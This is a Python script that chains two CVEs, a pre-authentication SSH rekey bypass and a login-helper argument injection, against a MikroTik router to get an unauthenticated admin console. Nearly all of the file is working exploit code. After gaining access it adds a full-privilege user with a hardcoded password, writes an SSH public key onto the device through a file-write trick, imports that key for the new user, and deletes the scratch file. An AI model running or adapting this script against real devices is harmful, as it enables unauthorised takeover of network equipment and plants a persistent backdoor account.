#!/usr/bin/env python3
"""Create a MikroTik user and import an SSH public key via the proven
unauthenticated full-admin console (CVE-2026-67279 + CVE-2026-86060).

Runs inside the Cairn worker container (paramiko is only in the worker image).

Usage:
  python3 mikrotik_add_user.py --pubkey-file <path> [--user aleks]
                               [--password aleks.1234] [--group full]
                               [--host 10.5.0.1] [--port 2222]
"""
import argparse
import re
import socket
import sys
import time

import paramiko

IDENTITY, MASK, VEOF = b"0", b"4294967295", b"\x04"


def admin_console(host, port):
    """CVE-2026-67279 (pre-auth rekey) + CVE-2026-86060 (login-helper arg injection)."""
    s = socket.create_connection((host, port), timeout=10)
    t = paramiko.Transport(s)
    t.banner_timeout = t.auth_timeout = t.channel_timeout = 10
    t.completion_event = None
    t.start_client(timeout=10)
    try:
        t.auth_password("-2", "x")  # username '-2' -> fd-2 policy frame
    except Exception as e:
        print("[1] auth_password('-2') ->", type(e).__name__)
    t.renegotiate_keys()  # pre-auth rekey bypasses the userauth gate
    print("[2] rekey OK")
    try:
        t.is_authenticated = lambda: True
    except Exception:
        pass
    chan = t.open_session(timeout=10)
    chan.get_pty(term="vt100", width=200, height=50)
    chan.invoke_shell()
    time.sleep(0.6)
    chan.send(IDENTITY + b"\x00" + MASK + b"\x00" + VEOF + VEOF)
    buf = b""
    end = time.time() + 12
    while time.time() < end:
        if chan.recv_ready():
            buf += chan.recv(65536)
            if b"\x1b[6n" in buf:  # cursor-position query -> answer
                chan.send(b"\x1b[24;80R")
                buf = buf.replace(b"\x1b[6n", b"", 1)
            if b"] >" in buf:
                break
        time.sleep(0.02)
    print("[3] prompt:", b"] >" in buf)
    return t, chan


def run(chan, cmd, settle=1.2, tmo=20):
    chan.send(cmd.encode() + b"\r")
    b = b""
    end = time.time() + tmo
    while time.time() < end:
        if chan.recv_ready():
            b += chan.recv(65536)
            if b"] >" in b:
                break
        time.sleep(0.02)
    time.sleep(settle)
    while chan.recv_ready():
        b += chan.recv(65536)
    out = re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ", "", b.decode(errors="replace"))
    print("\n$ %s\n%s" % (cmd, out))
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--pubkey-file", required=True)
    ap.add_argument("--user", default="aleks")
    ap.add_argument("--password", default="aleks.1234")
    ap.add_argument("--group", default="full")
    ap.add_argument("--host", default="10.5.0.1")
    ap.add_argument("--port", type=int, default=2222)
    ap.add_argument("--scratch-file", default="cairn.pub.rsc")
    ap.add_argument("--key-info", default="", help="key comment used for idempotency check")
    args = ap.parse_args()

    pub = open(args.pubkey_file).read().strip()
    if not args.key_info:
        args.key_info = pub.split()[-1] if len(pub.split()) > 2 else pub
    if not pub.startswith(("ssh-", "ecdsa-")):
        sys.exit("public key file does not look like an SSH public key")

    t, chan = admin_console(args.host, args.port)
    try:
        run(chan, "/system resource print")
        before = run(chan, '/user print detail where name="%s"' % args.user)
        if "name=" + args.user not in before:
            run(chan, '/user add name="%s" group=%s password="%s"'
                % (args.user, args.group, args.password))
        else:
            print("[*] user %s already exists; ensuring group/password" % args.user)
            run(chan, '/user set [find where name="%s"] group=%s password="%s"'
                % (args.user, args.group, args.password))
        run(chan, '/user print detail where name="%s"' % args.user)

        # File-write primitive proven in run 1: /system script export creates the
        # file, /file set writes raw text into it.
        keys = run(chan, "/user ssh-keys print detail")
        if ("user=" + args.user) in keys and args.key_info in keys:
            print("[*] key for %s already present; skipping import" % args.user)
        else:
            run(chan, "/system script export file=cairn.pub")
            run(chan, '/file set %s contents="%s"' % (args.scratch_file, pub))
            run(chan, '/file print detail where name="%s"' % args.scratch_file)
            run(chan, "/user ssh-keys import public-key-file=%s user=%s"
                % (args.scratch_file, args.user))
            run(chan, "/user ssh-keys print detail")

        run(chan, "/file remove %s" % args.scratch_file)
        run(chan, "/file print detail where name=\"cairn.pub.rsc\"")
    finally:
        t.close()


if __name__ == "__main__":
    main()
